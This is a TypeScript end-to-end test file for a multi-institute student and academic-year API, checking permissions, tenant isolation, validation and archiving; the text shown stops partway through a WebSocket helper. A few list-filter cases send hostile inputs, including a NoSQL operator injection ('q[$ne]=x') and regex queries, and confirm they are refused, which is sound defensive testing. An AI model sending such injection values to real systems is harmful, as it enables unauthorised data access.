/**
 * Phase 3.1, Wave 2 — the student API on the platform, proved over real HTTP
 * with two institutes in one database.
 *
 *   T-7   creating, placing, changing, archiving, restoring and deleting
 *   T-8   what archiving closes; a parent is matched by the recorded guardian
 *   T-10  /students and /academic-years: who may, and only their own institute
 *   T-12  downloads that cannot run anything
 *
 * The rules that need no database are in student-wave2.test.ts.
 *
 *   TEST_MONGO_URI=mongodb://127.0.0.1:<port>/test \
 *     npx ts-node --transpile-only scripts/safety/student-wave2.e2e.test.ts
 *
 * Needs a replica set. E2E_TENANT_ENFORCEMENT=enforce repeats it in enforce mode.
 * It starts itself once more, with --existing, to ask the existing system.
 */

import { bootLocalApp } from './localHarness'; // first: it blanks .env
import { spawnSync } from 'child_process';
import { createHash, randomBytes } from 'crypto';
import http from 'http';
import path from 'path';
import type { AddressInfo } from 'net';
import { Checks, request, type Res } from './e2eHarness';

const PASSWORD = `Tst-${randomBytes(9).toString('hex')}!9Aa`;
const REPO = path.resolve(__dirname, '..', '..');
const PROBE_MAX = 25;
const EXPORT_MAX = 14;
const EXPORT_ROWS = 60;
const NOBODY = 'f'.repeat(24);

/** Every endpoint, the permission it asks for, and what it says to someone who holds it and sends nothing useful. */
const ENDPOINTS: [string, string, string, number][] = [
  ['GET', '/api/students', 'students.read', 200],
  ['GET', '/api/students/export', 'students.export', 200],
  ['POST', '/api/students', 'students.create', 400],
  ['POST', '/api/students/bulk', 'students.update', 400],
  ['GET', `/api/students/${NOBODY}`, 'students.read', 404],
  ['PATCH', `/api/students/${NOBODY}`, 'students.update', 400],
  ['POST', `/api/students/${NOBODY}/archive`, 'students.update', 404],
  ['POST', `/api/students/${NOBODY}/restore`, 'students.update', 404],
  ['DELETE', `/api/students/${NOBODY}`, 'students.delete', 404],
  ['GET', '/api/academic-years', 'classes.read', 200],
  ['POST', '/api/academic-years', 'classes.manage', 400],
  ['PATCH', `/api/academic-years/${NOBODY}`, 'classes.manage', 400],
  ['POST', `/api/academic-years/${NOBODY}/make-current`, 'classes.manage', 404],
];

/** The existing system has none of this: an administrator gets what any unknown address gets. */
async function existingSystem() {
  const { port, close } = await bootLocalApp('existing');
  try {
    const User = require('../../src/models/User').default; // eslint-disable-line @typescript-eslint/no-var-requires
    await User.create({ name: 'Existing admin', email: 'existing@wave2.test', password: PASSWORD, role: 'admin', status: 'approved' });
    const login = await request(port, 'POST', '/api/auth/login', { body: { email: 'existing@wave2.test', password: PASSWORD } });
    const token = login.json?.token;
    const works = await request(port, 'GET', '/api/users', { token });
    const strip = (r: Res, url: string) => `${r.status} ${r.raw.split(url).join('URL')}`;
    const wrong: string[] = [];
    for (const [method, url] of ENDPOINTS) {
      const unknown = url.replace(/students|academic-years/, 'no-such-thing');
      const [got, want] = [await request(port, method, url, { token, body: {} }), await request(port, method, unknown, { token, body: {} })];
      if (got.status !== 404 || strip(got, url) !== strip(want, unknown)) wrong.push(`${method} ${url}: ${strip(got, url)} / ${strip(want, unknown)}`);
    }
    console.log(`EXISTING ${JSON.stringify({ signedIn: works.status === 200, wrong })}`);
  } finally {
    await close();
  }
}

async function main() {
  const t = new Checks();
  const uri = process.env.TEST_MONGO_URI as string;
  const { port, mongoose, close } = await bootLocalApp('platform', {
    ACCOUNT_KEY_PROBE_MAX: String(PROBE_MAX),
    STUDENT_EXPORT_MAX: String(EXPORT_MAX),
    STUDENT_EXPORT_MAX_ROWS: String(EXPORT_ROWS),
    GUARDIAN_VERIFY_MAX: '1000',
    ALLOW_PUBLIC_REGISTER: 'true',
  });

  /* eslint-disable @typescript-eslint/no-var-requires */
  const { withoutTenantScope, runWithTenant } = require('../../src/core/tenancy/context');
  const { setAppExperience } = require('../../src/core/platform/appExperience');
  const { STUDENT_RECORDS, STUDENT_BELONGINGS } = require('../../src/core/students/records');
  const { instituteStudentFilter } = require('../../src/utils/instituteAudience');
  const socketService = require('../../src/services/SocketService').default;
  const WebSocket = require('ws');
  const ExcelJS = require('exceljs');
  const model = (name: string) => require(`../../src/models/${name}`).default;
  /* eslint-enable @typescript-eslint/no-var-requires */
  const User = model('User');
  const db = mongoose.connection.db!;
  const col = (name: string) => db.collection(name);
  const { ObjectId } = mongoose.Types;
  const unscoped = <T>(fn: () => Promise<T>) => withoutTenantScope('e2e:student-wave2', fn) as Promise<T>;
  /** Everything the API ever answered, to be searched for what it must never say. */
  const said: string[] = [];
  const call = async (method: string, url: string, token?: string, body?: unknown, headers?: Record<string, string>): Promise<Res> => {
    const r = await request(port, method, url, { token, body, headers });
    if (/^\/api\/(students|academic-years)/.test(url)) said.push(r.raw);
    return r;
  };
  const say = (r: Res) => `${r.status} ${r.raw.slice(0, 300)}`;
  const is = (label: string, r: Res, status: number, also: unknown = true) => t.check(label, r.status === status && Boolean(also), say(r));
  const refused = (label: string, r: Res, status: number, code: string, field?: string) =>
    t.check(label, r.status === status && r.json?.code === code && Boolean(r.json?.message) && (!field || Boolean(r.json?.fields?.[field])), say(r));
  const same = (label: string, got: unknown, want: unknown) =>
    t.check(label, JSON.stringify(got) === JSON.stringify(want), `got ${JSON.stringify(got)}, want ${JSON.stringify(want)}`);

  const signIn = (email: string, password = PASSWORD) => call('POST', '/api/auth/login', undefined, { email, password, session: 'refresh' });
  const login = async (tag: string, password = PASSWORD): Promise<string> => {
    const r = await signIn(`${tag}@wave2.test`, password);
    if (!r.json?.token) throw new Error(`login ${tag}: ${say(r)}`);
    return r.json.token;
  };
  const account = async (org: string, tag: string, role: string, extra: Record<string, unknown> = {}) => {
    const user = await unscoped<{ _id: unknown }>(() =>
      User.create({ name: `Name of ${tag}`, email: `${tag}@wave2.test`, password: PASSWORD, role, status: 'approved', orgId: org, ...extra }),
    );
    return String(user._id);
  };
  const stored = (id: string) => col('users').findOne({ _id: new ObjectId(id) });
  const tokenOf = (link: string) => new URL(link, 'http://x.invalid').searchParams.get('token');

  try {
    /* ══ Two institutes ═════════════════════════════════════════════════════ */
    // Wave 1's migration: what decides between two people saving one code at once.
    const { key: codeKey, ...codeOptions } = require('../../src/models/User').USER_CODE_INDEX; // eslint-disable-line @typescript-eslint/no-var-requires
    await col('users').createIndex(codeKey, codeOptions);
    await unscoped(() => model('PlatformUser').create({ name: 'Owner', email: 'owner@wave2.test', password: PASSWORD, role: 'owner' }));
    const owner = (await call('POST', '/api/platform/login', undefined, { email: 'owner@wave2.test', password: PASSWORD })).json?.token;
    await call('POST', '/api/platform/plans/seed-defaults', owner, {});
    const onboard = async (key: string) => {
      const r = await call('POST', '/api/platform/orgs/onboard', owner, {
        organization: { name: `Institute ${key}`, slug: `wave2-${key}`, status: 'active' },
        configuration: {
          classLevels: [
            { key: '5', label: 'Class 5' },
            { key: '10', label: 'Grade Ten', aliases: ['X'] },
            { key: 'dropper', label: 'Dropper Batch' },
          ],
          subjects: [{ name: 'Physics' }],
        },
        subscription: { planKey: 'professional' },
        admin: { name: `Admin ${key}`, email: `admin-${key}@wave2.test`, password: PASSWORD },
      });
      if (!r.json?.orgId || !r.json.complete) throw new Error(`onboard ${key}: ${say(r)}`);
      const admin = await login(`admin-${key}`);
      for (const [name, classLevels] of [['Morning', ['10', 'dropper']], ['Evening', ['10']], [`Only ${key}`, ['dropper']]] as const) {
        const made = await call('POST', '/api/schedule/batches', admin, { name, classLevels });
        if (made.status !== 201) throw new Error(`batch ${name}: ${say(made)}`);
      }
      const org = String(r.json.orgId);
      await account(org, `teacher-${key}`, 'teacher', { empCode: `T-${key}` });
      return { org, admin, teacher: await login(`teacher-${key}`) };
    };
    const A = await onboard('a');
    const B = await onboard('b');
    const limits = (org: string, students: number) =>
      call('PUT', `/api/platform/orgs/${org}/subscription`, owner, { overrides: { limits: { students } } });
    const inA = <T>(fn: () => Promise<T>) => runWithTenant({ orgId: A.org, source: 'script' }, fn) as Promise<T>;

    const person = (tag: string, extra: Record<string, unknown> = {}) => ({
      name: `Name of ${tag}`,
      email: `${tag}@wave2.test`,
      empCode: tag.toUpperCase(),
      classLevel: '5',
      access: 'none',
      ...extra,
    });
    const create = (tag: string, extra: Record<string, unknown> = {}, token = A.admin) => call('POST', '/api/students', token, person(tag, extra));
    const made = async (tag: string, extra: Record<string, unknown> = {}, token = A.admin): Promise<string> => {
      const r = await create(tag, extra, token);
      if (r.status !== 201) throw new Error(`create ${tag}: ${say(r)}`);
      return r.json.student.id;
    };

    /* ══ Who may ════════════════════════════════════════════════════════════ */
    t.section('T-10  who may');
    const holding = async (tag: string, permissions: string[]) => {
      const role = await unscoped<{ _id: unknown }>(() =>
        model('Role').create({ orgId: A.org, key: tag, name: tag, permissions, isSystem: false, isActive: true }),
      );
      await account(A.org, tag, 'teacher', { empCode: `T-${tag}`, roleIds: [role._id] });
      return login(tag);
    };
    const permissions = [...new Set(ENDPOINTS.map(([, , permission]) => permission))];
    const holders = new Map<string, string>();
    for (const permission of permissions) holders.set(permission, await holding(`only-${permission.replace('.', '-')}`, [permission]));
    for (const [method, url, permission, want] of ENDPOINTS) {
      const answers = await Promise.all(permissions.map((p) => call(method, url, holders.get(p), method === 'GET' ? undefined : {})));
      const got = answers.map((r, i) => `${permissions[i]}=${r.status}`).filter((s) => !s.endsWith('=403'));
      same(`${method} ${url.replace(NOBODY, ':id')} needs ${permission}, and nothing else will do`, got, [`${permission}=${want}`]);
    }
    await account(A.org, 'pupil', 'student', { empCode: 'PUPIL', classLevel: 'Class 5' });
    const pupil = await login('pupil');
    await setAppExperience(A.org, { registrationPolicy: 'approval', roles: { student: true, parent: true } });
    await account(A.org, 'parent0', 'parent');
    const parent0 = await login('parent0');
    const statuses = async (token: string | undefined) =>
      [...new Set(await Promise.all(ENDPOINTS.map(([method, url]) => call(method, url, token, method === 'GET' ? undefined : {}).then((r) => r.status))))].sort().join();
    same('a student: never', await statuses(pupil), '403');
    same('a parent: never', await statuses(parent0), '403');
    same('nobody signed in', await statuses(undefined), '401');
    same('the platform’s own staff, with a console session', await statuses(owner), '403');
    const teacher = await Promise.all(ENDPOINTS.map(([method, url, p]) => call(method, url, A.teacher, method === 'GET' ? undefined : {}).then((r) => (r.status === 403 ? p : null))));
    same('a new institute’s teacher: all but exporting, deleting and the years', [...new Set(teacher.filter(Boolean))], ['students.export', 'students.delete', 'classes.manage']);

    t.section('T-10  the existing system');
    const existing = spawnSync(process.execPath, ['-r', 'ts-node/register/transpile-only', __filename, '--existing'], {
      cwd: REPO,
      encoding: 'utf8',
      timeout: 90_000,
      env: { ...process.env, TEST_MONGO_URI: uri },
    });
    const answer = JSON.parse(/EXISTING (.*)/.exec(existing.stdout)?.[1] ?? 'null');
    t.check('an administrator there is signed in', answer?.signedIn === true, existing.stdout.slice(-300) + existing.stderr.slice(-600));
    same('and every one of these addresses is as unknown as any other', answer?.wrong, []);
    await col('users').deleteOne({ email: 'existing@wave2.test' });

    /* ══ Academic years ═════════════════════════════════════════════════════ */
    t.section('academic years');
    const year = (key: string, extra: Record<string, unknown> = {}, token = A.admin) =>
      call('POST', '/api/academic-years', token, { key, startDate: `${key.slice(0, 4)}-04-01`, endDate: `${Number(key.slice(0, 4)) + 1}-03-31`, ...extra });
    const y26 = await year('2026-27');
    const { id: y26id, ...y26rest } = y26.json ?? {};
    is('one is created', y26, 201);
    same('  … planned, and not current', y26rest, { key: '2026-27', label: '2026-27', startDate: '2026-04-01', endDate: '2027-03-31', status: 'planned', isCurrent: false });
    const y27 = (await year('2027-28', { label: 'Next year' })).json?.id;
    const yB = (await year('2026-27', {}, B.admin)).json?.id;
    t.check('another institute has its own of the same name', Boolean(yB));
    refused('a name is used once', await year('2026-27'), 409, 'ACADEMIC_YEAR_EXISTS', 'key');
    await year('Summer', { startDate: '2026-05-01', endDate: '2026-06-30' });
    refused('  … in any capitals', await year('SUMMER', { startDate: '2026-05-01', endDate: '2026-06-30' }), 409, 'ACADEMIC_YEAR_EXISTS', 'key');
    refused('it cannot end before it starts', await year('2030-31', { endDate: '2030-01-01' }), 400, 'INVALID_FIELDS', 'endDate');
    refused('  … nor be changed to', await call('PATCH', `/api/academic-years/${y26id}`, A.admin, { endDate: '2026-04-01' }), 400, 'INVALID_FIELDS', 'endDate');
    refused('being current is not a field', await call('PATCH', `/api/academic-years/${y26id}`, A.admin, { isCurrent: true }), 400, 'INVALID_FIELDS', 'isCurrent');
    const current = (id: string, token = A.admin) => call('POST', `/api/academic-years/${id}/make-current`, token, {});
    const nowCurrent = async () => (await call('GET', '/api/academic-years', A.admin)).json.items.filter((y: any) => y.isCurrent).map((y: any) => y.key);
    const first = await current(y26id);
    is('one is made current, and active with it', first, 200, first.json?.isCurrent && first.json.status === 'active');
    refused('the current year cannot be closed', await call('PATCH', `/api/academic-years/${y26id}`, A.admin, { status: 'closed' }), 409, 'ACADEMIC_YEAR_CURRENT');
    is('another takes its place', await current(y27), 200);
    same('  … and only that one is current', await nowCurrent(), ['2027-28']);
    const racing = await Promise.all([y26id, y27, y26id, y27, y26id, y27].map((id) => current(id)));
    same('six at once all succeed, and one year is current', [racing.map((r) => r.status).join(), (await nowCurrent()).length], ['200,200,200,200,200,200', 1]);
    await current(y26id);
    is('the one before can then be closed', await call('PATCH', `/api/academic-years/${y27}`, A.admin, { status: 'closed', label: 'Later' }), 200);
    same('newest first', (await call('GET', '/api/academic-years', A.admin)).json.items.map((y: any) => y.label), ['Later', 'Summer', '2026-27']);

    /* ══ Creating ═══════════════════════════════════════════════════════════ */
    t.section('T-7  creating a student');
    const guardians = [
      { name: 'Ravi Rao', relation: 'Father', phone: '+91 98111 11111' },
      { name: 'Mina Rao', relation: 'Mother', phone: '9822222222', email: 'Mina@wave2.test', isPrimary: true },
    ];
    const full = await create('asha', {
      name: '  Asha   Rao ', email: 'Asha@Wave2.test', classLevel: 'x', batch: 'morning', phone: '98000 00001',
      dateOfBirth: '2011-02-03', gender: 'female', guardians, access: 'invite',
    });
    const asha = full.json?.student?.id;
    is('with everything', full, 201);
    const { createdAt, updatedAt, inviteExpiresAt, ...rest } = full.json?.student ?? {};
    same('  … is answered with exactly these fields', rest, {
      id: asha,
      name: 'Asha Rao', email: 'asha@wave2.test', phone: '98000 00001', empCode: 'ASHA', classLevel: 'Class 10', classKey: '10', classLabel: 'Grade Ten',
      batch: 'Morning', academicYearId: y26id, profileImage: null, status: 'active', access: 'invited', archivedAt: null,
      dateOfBirth: '2011-02-03', gender: 'female',
      guardians: [
        { name: 'Ravi Rao', relation: 'Father', phone: '+91 98111 11111', email: null, isPrimary: false },
        { name: 'Mina Rao', relation: 'Mother', phone: '9822222222', email: 'mina@wave2.test', isPrimary: true },
      ],
      registrationSource: 'admin', archivedBy: null,
    });
    t.check('  … and when it was made and the invitation ends', Boolean(createdAt && updatedAt) && new Date(inviteExpiresAt) > new Date());
    const record = await stored(asha);
    same('it is an ordinary student account of this institute', [record?.role, record?.status, record?.orgId, record?.accountType], ['student', 'approved', A.org, 'INSTITUTE_STUDENT']);
    t.check('the invitation is a link, once', /\/accept-invite\?token=.{32,}/.test(full.json?.invite?.link ?? '') && Object.keys(full.json.invite).sort().join() === 'expiresAt,link', JSON.stringify(full.json?.invite));
    is('reading them never shows it again', await call('GET', `/api/students/${asha}`, A.admin), 200, !said[said.length - 1].includes(String(tokenOf(full.json.invite.link))));
    t.check('nobody can sign in before accepting', (await signIn('asha@wave2.test')).status >= 400);
    const accept = (link: string, password = PASSWORD) => call('POST', '/api/auth/accept-invite', undefined, { token: tokenOf(link), password });
    is('the invitation is accepted', await accept(full.json.invite.link), 200);
    is('  … once', await accept(full.json.invite.link), 400);
    const ashaToken = await login('asha');
    same('  … and the student has access', (await call('GET', `/api/students/${asha}`, A.admin)).json?.access, 'active');
    const me = await call('GET', '/api/users/me', ashaToken);
    t.check('their own account does not carry what staff recorded', !/Ravi Rao|9822222222|2011-02-03|"gender"/.test(me.raw), say(me));

    const quiet = await create('quiet');
    const quietId = quiet.json?.student?.id;
    is('on record only', quiet, 201, quiet.json?.student?.access === 'none' && !quiet.json.invite && quiet.json.student.inviteExpiresAt === null);
    t.check('  … nobody can sign in', (await signIn('quiet@wave2.test')).status >= 400);
    const late = await call('POST', '/api/students/bulk', A.admin, { ids: [quietId], action: 'invite' });
    is('  … until invited later', late, 200, late.json?.invites?.length === 1 && (await accept(late.json.invites[0].link)).status === 200 && Boolean(await login('quiet')));
    is('in no academic year, when asked', await create('noyear', { academicYearId: null }), 201, JSON.parse(said[said.length - 1]).student.academicYearId === null);
    is('in another year, when asked', await create('lateryear', { academicYearId: y27 }), 201, JSON.parse(said[said.length - 1]).student.academicYearId === y27);

    for (const [label, extra, status, code, field] of [
      ['a class the institute does not have', { classLevel: '7' }, 400, 'CLASS_UNKNOWN', 'classLevel'],
      ['a batch of another class', { classLevel: 'dropper', batch: 'Evening' }, 400, 'BATCH_NOT_IN_CLASS', 'batch'],
      ['a class with batches and none chosen', { classLevel: '10' }, 400, 'BATCH_NOT_IN_CLASS', 'batch'],
      ['another institute’s batch', { classLevel: 'dropper', batch: 'Only b' }, 400, 'BATCH_NOT_IN_CLASS', 'batch'],
      ['another institute’s year', { academicYearId: yB }, 400, 'ACADEMIC_YEAR_NOT_FOUND', 'academicYearId'],
      ['a code a classmate has', { empCode: 'ASHA' }, 409, 'CODE_TAKEN', 'empCode'],
      ['an email a classmate has', { email: 'ASHA@wave2.test' }, 409, 'EMAIL_UNAVAILABLE', 'email'],
      ['an administrator’s email', { email: 'admin-b@wave2.test' }, 409, 'EMAIL_UNAVAILABLE', 'email'],
      ['a password', { password: PASSWORD }, 400, 'INVALID_FIELDS', 'password'],
      ['a role', { role: 'admin' }, 400, 'INVALID_FIELDS', 'role'],
      ['an institute, even the right one', { orgId: A.org }, 400, 'TENANT_FIELD_REJECTED', undefined],
    ] as [string, Record<string, unknown>, number, string, string | undefined][]) {
      refused(`refused: ${label}`, await create('never', extra), status, code, field);
    }
    same('  … and none of them was created', await col('users').countDocuments({ $or: [{ empCode: 'NEVER' }, { email: 'never@wave2.test' }] }), 0);
    const four = await Promise.all([1, 2, 3, 4].map((i) => create(`race${i}`, { empCode: 'RACE', email: `race${i}@wave2.test` })));
    t.check('four at once with one code: one is created', four.map((r) => r.status).sort().join() === '201,409,409,409' && four.every((r) => r.status === 201 || r.json?.code === 'CODE_TAKEN'), four.map(say).join(' | '));
    const mails = await Promise.all([1, 2, 3].map((i) => create(`mail${i}`, { email: 'onemail@wave2.test' })));
    t.check('three at once with one email: one is created', mails.map((r) => r.status).sort().join() === '201,409,409' && mails.every((r) => r.status === 201 || r.json?.code === 'EMAIL_UNAVAILABLE'), mails.map(say).join(' | '));
    const shared = await create('shared', { empCode: 'ASHA', email: 'asha-b@wave2.test' }, B.admin);
    is('another institute can use the same code', shared, 201);

    t.section('T-7  an unavailable email');
    await account(A.org, 'prober', 'admin');
    const prober = await login('prober');
    const [own, theirs] = [await create('p1', { email: 'quiet@wave2.test' }, prober), await create('p1', { email: 'asha-b@wave2.test' }, prober)];
    t.check('reads the same whoever holds it', own.status === 409 && own.raw === theirs.raw, `${say(own)} | ${say(theirs)}`);
    let tries = 2;
    while (tries < PROBE_MAX && (await create('p1', { email: 'asha-b@wave2.test' }, prober)).status === 409) tries++;
    refused(`and after ${PROBE_MAX} of them the account waits`, await create('p1', { email: 'asha-b@wave2.test' }, prober), 429, 'TOO_MANY_CONFLICTS');
    same('  … having had every one', tries, PROBE_MAX);

    /* ══ Lists ══════════════════════════════════════════════════════════════ */
    t.section('T-10  the list');
    await col('users').deleteMany({ orgId: A.org, role: 'student' });
    const ids: Record<string, string> = {};
    for (const [tag, name, classLevel, batch, code, phone] of [
      ['l1', 'bina', '10', 'Morning', 'C-3', '9000000001'], ['l2', 'Asha', '10', 'Evening', 'C-1', '9000000002'], ['l3', 'Chetan', 'dropper', 'Morning', 'C-2', '9000000003'],
      ['l4', 'asha (2)', '5', '', 'C-5', '9000000004'], ['l5', 'Dev.*', '5', '', 'C-4', '9000000005'],
    ]) ids[tag] = await made(tag, { name, classLevel, ...(batch ? { batch } : {}), empCode: code, phone });
    ids.p1 = await account(A.org, 'w1', 'student', { name: 'Waiting', status: 'pending', classLevel: 'Class 5' });
    ids.r1 = await account(A.org, 'w2', 'student', { name: 'Refused', status: 'rejected', classLevel: 'Class 5' });
    await call('POST', `/api/students/${ids.l5}/archive`, A.admin, { reason: 'alumni' });
    const list = (query = '', token = A.admin) => call('GET', `/api/students${query && `?${query}`}`, token);
    const names = async (query = '') => {
      const r = await list(query);
      return r.status === 200 ? r.json.items.map((s: any) => s.name).join() : say(r);
    };
    const whole = await list();
    same('everyone enrolled, by name whatever its capitals', [await names(), whole.json?.total, whole.json?.page, whole.json?.pageSize], ['Asha,asha (2),bina,Chetan', 4, 1, 25]);
    same('a row has exactly these fields', Object.keys(whole.json.items[0]), ['id', 'name', 'email', 'phone', 'empCode', 'classLevel', 'classKey', 'classLabel', 'batch', 'academicYearId', 'profileImage', 'status', 'access', 'archivedAt', 'createdAt']);
    for (const [query, want] of [
      ['sort=-createdAt', 'asha (2),Chetan,Asha,bina'],
      ['sort=empCode', 'Asha,Chetan,bina,asha (2)'],
      ['sort=classLevel', 'asha (2),Asha,bina,Chetan'],
      ['pageSize=2&page=2', 'bina,Chetan'],
      ['pageSize=2&page=9', ''],
      ['q=ASHA', 'Asha,asha (2)'],
      ['q=c-2', 'Chetan'],
      ['q=l1%40wave2', 'bina'],
      ['q=0000003', 'Chetan'],
      ['q=.*', ''],
      ['q=(2)', 'asha (2)'],
      ['classLevel=X', 'Asha,bina'],
      ['classLevel=Grade%20Ten&batch=Evening', 'Asha'],
      ['classLevel=Class%2010', 'Asha,bina'],
      ['batch=Morning', 'bina,Chetan'],
      ['classLevel=Nursery', ''],
      ['status=active', 'Asha,asha (2),bina,Chetan'],
      ['status=pending', 'Waiting'],
      ['status=rejected', 'Refused'],
      ['status=alumni', 'Dev.*'],
      ['status=transferred', ''],
      ['archived=only', 'Dev.*'],
      ['archived=include', 'Asha,asha (2),bina,Chetan,Dev.*'],
      ['q=.*&archived=include', 'Dev.*'],
      [`academicYearId=${y26id}`, 'Asha,asha (2),bina,Chetan'],
      [`academicYearId=${y27}`, ''],
      [`academicYearId=${yB}`, ''],
    ]) same(query, await names(query), want);
    for (const [query, field] of [['orderBy=name', 'orderBy'], ['q[$ne]=x', 'q[$ne]'], ['status=approved', 'status'], ['pageSize=1000', 'pageSize'], ['batch=a&batch=b', 'batch']]) {
      refused(`refused: ${query}`, await list(query), 400, 'INVALID_FILTER', field);
    }
    refused('refused: another institute as a filter', await list(`orgId=${B.org}`), 400, 'TENANT_FIELD_REJECTED');
    // The same name for many: every one exactly once across the pages.
    await col('users').insertMany(
      Array.from({ length: 45 }, (_, i) => ({ name: 'Same Name', email: `same${i}@wave2.test`, password: 'x', role: 'student', status: 'approved', accountType: 'INSTITUTE_STUDENT', orgId: A.org, classLevel: 'Class 5' })),
    );
    for (const sort of ['name', '-createdAt', 'empCode', 'classLevel']) {
      const seen: string[] = [];
      for (let page = 1; page <= 5; page++) seen.push(...(await list(`sort=${sort}&pageSize=10&page=${page}`)).json.items.map((s: any) => s.id));
      same(`by ${sort}: five pages hold 49 students, none twice`, [seen.length, new Set(seen).size], [49, 49]);
    }
    await col('users').deleteMany({ email: /^same\d+@/ });
    const headers = await fetch(`http://127.0.0.1:${port}/api/students`, { headers: { Authorization: `Bearer ${A.admin}` } });
    same('no copy is kept on the way', headers.headers.get('cache-control'), 'no-store');

    /* ══ Changing ═══════════════════════════════════════════════════════════ */
    t.section('T-7  changing a student');
    const patch = (id: string, body: unknown, token = A.admin) => call('PATCH', `/api/students/${id}`, token, body);
    const { l1, l2, l3 } = ids;
    const edited = await patch(l1, { name: 'Bina Das', phone: null, gender: 'female', dateOfBirth: '2010-01-31', guardians });
    is('details are changed and cleared', edited, 200, edited.json?.name === 'Bina Das' && edited.json.phone === null && edited.json.guardians.length === 2 && edited.json.batch === 'Morning');
    const cleared = await patch(l1, { gender: '', dateOfBirth: null, guardians: [] });
    const raw = await stored(l1);
    t.check('what is cleared is gone from the record', cleared.status === 200 && !['phone', 'gender', 'dateOfBirth', 'guardians'].some((f) => f in (raw ?? {})), JSON.stringify(raw));
    refused('an empty change', await patch(l1, {}), 400, 'INVALID_FIELDS');
    refused('a field nobody knows', await patch(l1, { section: 'A' }), 400, 'INVALID_FIELDS', 'section');
    refused('archiving is not a field', await patch(l1, { archivedAt: null }), 400, 'INVALID_FIELDS', 'archivedAt');
    refused('a classmate’s code', await patch(l1, { empCode: 'C-1' }), 409, 'CODE_TAKEN', 'empCode');
    refused('a classmate’s email', await patch(l1, { email: 'l2@wave2.test' }), 409, 'EMAIL_UNAVAILABLE', 'email');
    is('one’s own are fine', await patch(l1, { empCode: 'C-3', email: 'l1@wave2.test' }), 200);
    const moved = await patch(l1, { classLevel: 'Dropper Batch', batch: 'Only a' });
    is('moved to another class', moved, 200, moved.json?.classLevel === 'dropper' && moved.json.batch === 'Only a');
    refused('a class whose batches do not include theirs', await patch(l1, { classLevel: '10' }), 400, 'BATCH_NOT_IN_CLASS', 'batch');
    is('to a class without batches', await patch(l1, { classLevel: '5', batch: null }), 200, !(await stored(l1))?.batch);
    // Their class gained batches after they joined.
    const five = await call('POST', '/api/schedule/batches', A.admin, { name: 'New five', classLevels: ['5'] });
    const same5 = await patch(l1, { name: 'Bina D', classLevel: '5', batch: null });
    is('a form that sends the old placement back still saves the name', same5, 200, same5.json?.name === 'Bina D');
    await call('DELETE', `/api/schedule/batches/${five.json?._id}`, A.admin);
    is('into another year, and out of any', await patch(l1, { academicYearId: y27 }), 200, (await patch(l1, { academicYearId: null })).json?.academicYearId === null);
    refused('another institute’s year', await patch(l1, { academicYearId: yB }), 400, 'ACADEMIC_YEAR_NOT_FOUND', 'academicYearId');

    // Older results sheets know a student by name.
    const sheet = (org: string, name: string, cls: string) => ({ orgId: org, name, class: cls, subject: 'Physics', marks: 5, outOf: 10, testDate: '2026-06-01', test: 'T' });
    await col('offlineresults').insertMany([
      sheet(A.org, 'Chetan', 'dropper'), sheet(A.org, 'Chetan', 'Class 10'), sheet(B.org, 'Chetan', 'dropper'),
      sheet(A.org, 'Twin', 'Class 5'),
    ]);
    const sheets = async (name: string) => (await col('offlineresults').find({ name }).toArray()).map((r) => `${r.orgId === A.org ? 'A' : 'B'} ${r.class}`).sort().join();
    is('a student with results in them is renamed', await patch(l3, { name: 'Chetan Lal' }), 200);
    same('  … and so are theirs, only here and only in their class', [await sheets('Chetan Lal'), await sheets('Chetan')], ['A dropper', 'A Class 10,B dropper']);
    const twin1 = await made('twin1', { name: 'Twin' });
    await made('twin2', { name: 'Twin' });
    is('one of two classmates of one name is renamed', await patch(twin1, { name: 'Twin One' }), 200);
    same('  … and results that may be the other’s stay', await sheets('Twin'), 'A Class 5');

    /* ══ Archiving ══════════════════════════════════════════════════════════ */
    t.section('T-8  which parent is let in');
    const arc = await made('arc', { name: 'Archie', classLevel: '10', batch: 'Morning', guardians: [guardians[1]], phone: '9777777777', access: 'none' });
    const arcInvite = await call('POST', '/api/students/bulk', A.admin, { ids: [arc], action: 'invite' });
    await accept(arcInvite.json.invites[0].link);
    const session = (await signIn('arc@wave2.test')).json;
    await setAppExperience(A.org, { registrationPolicy: 'open', roles: { student: true, parent: true } });
    const parentOf = (tag: string, wardCode: string, wardPhone: string) =>
      call('POST', '/api/auth/register', undefined, { name: `Parent ${tag}`, email: `${tag}@wave2.test`, phone: '9123456780', password: PASSWORD, role: 'parent', registrationSource: 'mobile', session: 'refresh', wardCode, wardPhone }, { 'X-Org-Id': A.org });
    const byOwn = await parentOf('par-own', 'ARC', '9777777777');
    refused('not by the number the student can change', byOwn, 400, 'WARD_NOT_VERIFIED');
    const byWrong = await parentOf('par-wrong', 'ARC', '9777777770');
    t.check('  … which reads like any wrong number', byOwn.raw === byWrong.raw, byWrong.raw);
    const byGuardian = await parentOf('par-ok', 'ARC', '+91 98222-22222');
    t.check('by the number the institute recorded for a guardian', byGuardian.status < 300, say(byGuardian));
    await account(A.org, 'noguard', 'student', { empCode: 'NOGUARD', phone: '9666666666', classLevel: 'Class 5' });
    const byStudent = await parentOf('par-old', 'NOGUARD', '9666666666');
    t.check('by the student’s own only where none is recorded', byStudent.status < 300, say(byStudent));
    const links = (await call('GET', '/api/guardian-links', A.admin)).json;
    const pending = await col('guardianlinks').findOne({ studentId: new ObjectId(arc) });
    t.check('the administrator sees the request', JSON.stringify(links ?? '').includes(String(pending?._id)), JSON.stringify(links)?.slice(0, 200));
    is('  … and verifies it', await call('POST', `/api/guardian-links/${pending?._id}/verify`, A.admin, {}), 200);
    const parent = await login('par-ok');
    const ward = async () => {
      const r = await call('GET', '/api/parent/wards', parent);
      const reads = await Promise.all(['results', 'attendance', 'progress'].map((what) => call('GET', `/api/parent/wards/${arc}/${what}`, parent)));
      return `${r.raw.includes('Archie') ? 'listed' : 'not listed'} ${reads.map((x) => x.status).join()}`;
    };

    t.section('T-8  what archiving closes, and restoring opens');
    await col('pushdevices').insertOne({ orgId: A.org, userId: new ObjectId(arc), installationId: 'i1', token: 'ExponentPushToken[arc]', platform: 'android', lastRegisteredAt: new Date() });
    await col('users').updateOne({ _id: new ObjectId(arc) }, { $set: { pushToken: 'ExponentPushToken[arc-old]' } });
    const sockets = http.createServer();
    socketService.init(sockets);
    await new Promise<void>((r) => sockets.listen(0, '127.0.0.1', r));
    /** 'open' once signed in, and 'closed' when the server ends it. */
    const connect = (token: string) => {
      const ws = new WebSocket(`ws://127.0.0.1:${(sockets.address() as AddressInfo).port}/socket.io/?EIO=4&transport=websocket`);
      const state = { now: 'connecting', ws };
      ws.on('message', (data: Buffer) => {
        const text = String(data);
        if (text.startsWith('0')) ws.send(`40${JSON.stringify({ token })}`);
        else if (text === '2') ws.send('3');
